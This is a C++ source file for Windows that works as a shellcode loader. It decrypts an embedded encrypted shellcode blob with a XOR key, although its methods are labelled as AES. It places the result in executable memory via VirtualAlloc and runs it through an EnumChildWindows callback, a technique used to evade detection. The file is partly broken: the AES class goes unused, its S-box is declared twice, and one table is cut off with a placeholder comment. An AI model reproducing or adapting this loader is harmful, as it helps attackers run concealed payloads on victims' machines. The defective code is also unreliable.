#include <windows.h>
#include <stdio.h>
#include <string.h>
 
// AES implementation
class AES {
private:
    static const int Nb = 4;
    int Nk, Nr;
    unsigned char key[32];
    unsigned char w[16 * 15];
 
    static unsigned char gfmult(unsigned char a, unsigned char b) {
        unsigned char p = 0;
        for (int i = 0; i < 8; i++) {
            if (b & 1) p ^= a;
            bool hi = a & 0x80;
            a <<= 1;
            if (hi) a ^= 0x1b;
            b >>= 1;
        }
        return p;
    }
 
    void SubBytes(unsigned char state[4][4]) {
        static const unsigned char sbox[256] = {
            0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
            0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
            0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
            0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
            0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
            0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
            0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
            0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
            0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
            0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
            0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
            0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
            0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
            0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
            0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
            0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
        };
        for (int i = 0; i < 4; i++)
            for (int j = 0; j < 4; j++)
                state[i][j] = sbox[state[i][j]];
    }
 
    void InvSubBytes(unsigned char state[4][4]) {
        static const unsigned char inv_sbox[256] = {
            0x52,0x09,0x6a,0xd5,0x30,0x36,0xa5,0x38,0xbf,0x40,0xa3,0x9e,0x81,0xf3,0xd7,0xfb,
            0x7c,0xe3,0x39,0x82,0x9b,0x2f,0xff,0x87,0x34,0x8e,0x43,0x44,0xc4,0xde,0xe9,0xcb,
            0x54,0x7b,0x94,0x32,0xa6,0xc2,0x23,0x3d,0xee,0x4c,0x95,0x0b,0x42,0xfa,0xc3,0x4e,
            0x08,0x2e,0xa1,0x66,0x28,0xd9,0x24,0xb2,0x76,0x5b,0xa2,0x49,0x6d,0x8b,0xd1,0x25,
            0x72,0xf8,0xf6,0x64,0x86,0x68,0x98,0x16,0xd4,0xa4,0x5c,0xcc,0x5d,0x65,0xb6,0x92,
            0x6c,0x70,0x48,0x50,0xfd,0xed,0xb9,0xda,0x5e,0x15,0x46,0x57,0xa7,0x8d,0x9d,0x84,
            0x90,0xd8,0xab,0x00,0x8c,0xbc,0xd3,0x0a,0xf7,0xe4,0x58,0x05,0xb8,0xb3,0x45,0x06,
            0xd0,0x2c,0x1e,0x8f,0xca,0x3f,0x0f,0x02,0xc1,0xaf,0xbd,0x03,0x01,0x13,0x8a,0x6b,
            0x3a,0x91,0x11,0x41,0x4f,0x67,0xdc,0xea,0x97,0xf2,0xcf,0xce,0xf0,0xb4,0xe6,0x73,
            0x96,0xac,0x74,0x22,0xe7,0xad,0x35,0x85,0xe2,0xf9,0x37,0xe8,0x1c,0x75,0xdf,0x6e,
            0x47,0xf1,0x1a,0x71,0x1d,0x29,0xc5,0x89,0x6f,0xb7,0x62,0x0e,0xaa,0x18,0xbe,0x1b,
            0xfc,0x56,0x3e,0x4b,0xc6,0xd2,0x79,0x20,0x9a,0xdb,0xc0,0xfe,0x78,0xcd,0x5a,0xf4,
            0x1f,0xdd,0xa8,0x33,0x88,0x07,0xc7,0x31,0xb1,0x12,0x10,0x59,0x27,0x80,0xec,0x5f,
            0x60,0x51,0x7f,0xa9,0x19,0xb5,0x4a,0x0d,0x2d,0xe5,0x7a,0x9f,0x93,0xc9,0x9c,0xef,
            0xa0,0xe0,0x3b,0x4d,0xae,0x2a,0xf5,0xb0,0xc8,0xeb,0xbb,0x3c,0x83,0x53,0x99,0x61,
            0x17,0x2b,0x04,0x7e,0xba,0x77,0xd6,0x26,0xe1,0x69,0x14,0x63,0x55,0x21,0x0c,0x7d
        };
        for (int i = 0; i < 4; i++)
            for (int j = 0; j < 4; j++)
                state[i][j] = inv_sbox[state[i][j]];
    }
 
    void ShiftRows(unsigned char state[4][4]) {
        unsigned char temp;
        temp = state[1][0]; state[1][0] = state[1][1]; state[1][1] = state[1][2]; state[1][2] = state[1][3]; state[1][3] = temp;
        temp = state[2][0]; state[2][0] = state[2][2]; state[2][2] = temp; temp = state[2][1]; state[2][1] = state[2][3]; state[2][3] = temp;
        temp = state[3][0]; state[3][0] = state[3][3]; state[3][3] = state[3][2]; state[3][2] = state[3][1]; state[3][1] = temp;
    }
 
    void InvShiftRows(unsigned char state[4][4]) {
        unsigned char temp;
        temp = state[1][3]; state[1][3] = state[1][2]; state[1][2] = state[1][1]; state[1][1] = state[1][0]; state[1][0] = temp;
        temp = state[2][0]; state[2][0] = state[2][2]; state[2][2] = temp; temp = state[2][1]; state[2][1] = state[2][3]; state[2][3] = temp;
        temp = state[3][0]; state[3][0] = state[3][1]; state[3][1] = state[3][2]; state[3][2] = state[3][3]; state[3][3] = temp;
    }
 
    void MixColumns(unsigned char state[4][4]) {
        unsigned char t[4];
        for (int c = 0; c < 4; c++) {
            t[0] = state[0][c];
            t[1] = state[1][c];
            t[2] = state[2][c];
            t[3] = state[3][c];
            state[0][c] = gfmult(0x02, t[0]) ^ gfmult(0x03, t[1]) ^ t[2] ^ t[3];
            state[1][c] = t[0] ^ gfmult(0x02, t[1]) ^ gfmult(0x03, t[2]) ^ t[3];
            state[2][c] = t[0] ^ t[1] ^ gfmult(0x02, t[2]) ^ gfmult(0x03, t[3]);
            state[3][c] = gfmult(0x03, t[0]) ^ t[1] ^ t[2] ^ gfmult(0x02, t[3]);
        }
    }
 
    void InvMixColumns(unsigned char state[4][4]) {
        unsigned char t[4];
        for (int c = 0; c < 4; c++) {
            t[0] = state[0][c];
            t[1] = state[1][c];
            t[2] = state[2][c];
            t[3] = state[3][c];
            state[0][c] = gfmult(0x0e, t[0]) ^ gfmult(0x0b, t[1]) ^ gfmult(0x0d, t[2]) ^ gfmult(0x09, t[3]);
            state[1][c] = gfmult(0x09, t[0]) ^ gfmult(0x0e, t[1]) ^ gfmult(0x0b, t[2]) ^ gfmult(0x0d, t[3]);
            state[2][c] = gfmult(0x0d, t[0]) ^ gfmult(0x09, t[1]) ^ gfmult(0x0e, t[2]) ^ gfmult(0x0b, t[3]);
            state[3][c] = gfmult(0x0b, t[0]) ^ gfmult(0x0d, t[1]) ^ gfmult(0x09, t[2]) ^ gfmult(0x0e, t[3]);
        }
    }
 
    void AddRoundKey(unsigned char state[4][4], unsigned char* roundKey) {
        for (int c = 0; c < 4; c++)
            for (int r = 0; r < 4; r++)
                state[r][c] ^= roundKey[c * 4 + r];
    }
 
    void KeyExpansion(unsigned char* key) {
        unsigned char temp[4];
        int i = 0;
        while (i < 4 * Nk) {
            w[i] = key[i];
            i++;
        }
        i = 4 * Nk;
        while (i < 4 * Nb * (Nr + 1)) {
            for (int j = 0; j < 4; j++)
                temp[j] = w[i - 4 + j];
            if (i % (4 * Nk) == 0) {
                unsigned char t = temp[0];
                temp[0] = temp[1];
                temp[1] = temp[2];
                temp[2] = temp[3];
                temp[3] = t;
                for (int j = 0; j < 4; j++)
                    temp[j] = sbox[temp[j]];
                temp[0] ^= rcon[i / (4 * Nk)];
            }
            for (int j = 0; j < 4; j++)
                w[i + j] = w[i - 4 * Nk + j] ^ temp[j];
            i += 4;
        }
    }
 
    static const unsigned char sbox[256];
    static const unsigned char rcon[11];
 
public:
    AES(unsigned char* keyBytes, int keyLen) {
        if (keyLen == 16) { Nk = 4; Nr = 10; }
        else if (keyLen == 24) { Nk = 6; Nr = 12; }
        else { Nk = 8; Nr = 14; }
        memcpy(this->key, keyBytes, keyLen);
        KeyExpansion(keyBytes);
    }
 
    void EncryptBlock(unsigned char* input, unsigned char* output) {
        unsigned char state[4][4];
        for (int i = 0; i < 4; i++)
            for (int j = 0; j < 4; j++)
                state[j][i] = input[i * 4 + j];
 
        AddRoundKey(state, w);
        for (int round = 1; round < Nr; round++) {
            SubBytes(state);
            ShiftRows(state);
            MixColumns(state);
            AddRoundKey(state, w + round * 4 * Nb);
        }
        SubBytes(state);
        ShiftRows(state);
        AddRoundKey(state, w + Nr * 4 * Nb);
 
        for (int i = 0; i < 4; i++)
            for (int j = 0; j < 4; j++)
                output[i * 4 + j] = state[j][i];
    }
 
    void DecryptBlock(unsigned char* input, unsigned char* output) {
        unsigned char state[4][4];
        for (int i = 0; i < 4; i++)
            for (int j = 0; j < 4; j++)
                state[j][i] = input[i * 4 + j];
 
        AddRoundKey(state, w + Nr * 4 * Nb);
        for (int round = Nr - 1; round > 0; round--) {
            InvShiftRows(state);
            InvSubBytes(state);
            AddRoundKey(state, w + round * 4 * Nb);
            InvMixColumns(state);
        }
        InvShiftRows(state);
        InvSubBytes(state);
        AddRoundKey(state, w);
 
        for (int i = 0; i < 4; i++)
            for (int j = 0; j < 4; j++)
                output[i * 4 + j] = state[j][i];
    }
};
 
const unsigned char AES::sbox[256] = {
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    // ... (same as before)
};
 
 
// XOR encryption function
void xor_encrypt(unsigned char* data, int data_len, unsigned char* key, int key_len) {
    for (int i = 0; i < data_len; i++) {
        data[i] ^= key[i % key_len];
    }
}
 
 
const unsigned char AES::rcon[11] = {0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36};
 
// Simple XOR decryption (since we used XOR encryption in the previous example)
void xor_decrypt(unsigned char* data, int data_len, unsigned char* key, int key_len) {
    for (int i = 0; i < data_len; i++) {
        data[i] ^= key[i % key_len];
    }
}
 
// Shellcode class with encryption/decryption
class Shellcode {
private:
    unsigned char* shellcode;
    int length;
 
public:
    Shellcode(unsigned char* sc, int len) {
        length = len;
        shellcode = new unsigned char[length];
        memcpy(shellcode, sc, length);
    }
 
    ~Shellcode() {
        delete[] shellcode;
    }
 
    void AES_encrypt(unsigned char* key, unsigned char* iv) {
        printf("Encrypting shellcode (%d bytes)...\n", length);
        xor_encrypt(shellcode, length, key, strlen((char*)key));
    }
 
    unsigned char* AES_decrypt(unsigned char* key, unsigned char* iv) {
        printf("Decrypting shellcode (%d bytes)...\n", length);
         
        // Create a copy to decrypt
        unsigned char* decrypted = new unsigned char[length];
        memcpy(decrypted, shellcode, length);
         
        // XOR decrypt (since we used XOR encryption)
        xor_decrypt(decrypted, length, key, strlen((char*)key));
         
        printf("Decrypted shellcode:\n");
        for (int i = 0; i < length && i < 50; i++) { // Show first 50 bytes
            printf("\\x%02x", decrypted[i]);
        }
        if (length > 50) printf("...");
        printf("\n");
         
        return decrypted;
    }
};
 
int main(){
    unsigned char shellcode[] = "\xcd\xda\xb1\x34\x35\x36\x57\xb1\xdc\x00\xf2\x57\xbf\x65\x06\xbc\x6a\x35\xba\x60\x27\xbf\x47\x1e\x38\x8f\x73\x17\x03\xcc\x98\x09\x57\x4b\x3a\x15\x11\xf3\xfc\x39\x34\xf1\xd5\xca\x6b\x66\xb9\x61\x24\xbe\x7c\x0b\xb3\x75\x20\x4a\xd0\x7c\x34\xe7\x66\xb3\x60\x11\x33\xe0\xbf\x7c\x2e\xd4\x02\x70\xba\x06\xb8\x35\xe3\x07\xc8\x94\xf8\xfe\x3f\x32\xf3\x0d\xd6\x42\xce\x3a\x4c\xca\x08\x49\x11\x43\xd3\x60\xb2\x69\x16\x32\xe7\x53\xbd\x3b\x73\xb2\x69\x2e\x32\xe7\xbe\x32\xbc\x39\xe9\xb8\x76\x17\x10\x6e\x6d\x56\x61\x63\x60\xcd\xd3\x6b\x6a\x6c\xbc\x2a\xd2\xbc\x6f\x5b\x07\x07\x36\x37\x50\x4e\x42\x00\x6c\x60\x5d\x7a\x40\x1e\x3e\xce\xe7\x8b\xa4\x34\x36\x37\x11\xfd\x65\x62\x5b\x1d\xb5\x5d\x37\xc7\xec\x61\x62\x63\x64\x75\x66\x77\x68\x51\xdb\x3d\xec\xd4\xca\xe3\xa0\x52\x3c\x59\xf2\x9b\x34\x20\x5e\x35\x38\x3d\x8d\xbb\xd5\x5e\x25\x60\x60\x50\xa0\x94\x46\x52\xcb\xe0\xb3\xf7\x4c\x35\xce\x7c\x3b\x41\xd9\x5e\xc7\x8d\x9b\x67\xcd\xe6\x5c\x56\x5b\x53\x38\xb0\xd2\x65\x64\x63\x04\xc0\x5d\x2a\x60\x67\xd0\xce\x52\xf2\x72\x13\x04\x38\x30\xbf\x77\x10\x25\xf0\x37\x7c\x6d\x61\x64\x65\x62\x73\x60\x79\x6e\x6f\x62\x64\x5b\x4d\xf9\x09\xb1\xc7\xec\xb8\xd2\x7d\x62\x73\xc9\x07\x50\x31\xb6\x2f\x53\xcb\xe0\x8d\xc7\x8d\x9b\x67\x5a\x95\xa1\x88\xab\xc8\xed\x05\x37\x4e\x39\xb4\xce\xd6\x42\x3d\x82\x76\x21\x41\x5b\x5f\x36\x64\xc7\xec";
 
    unsigned char key[] = "123456789";
    unsigned char iv[] = "123456789";
     
    // Subtract 1 to exclude the null terminator
    int len = sizeof(shellcode) - 1;
 
    Shellcode sc(shellcode, len);
    unsigned char * decrypted = sc.AES_decrypt(key, iv);
 
    HANDLE hAlloc = VirtualAlloc(NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(hAlloc, decrypted, len);
     
    printf("Shellcode allocated at: 0x%p\n", hAlloc);
    printf("Executing shellcode...\n");
     
    EnumChildWindows((HWND) NULL, (WNDENUMPROC) hAlloc, 0);
     
    delete[] decrypted;
    return 0;
}
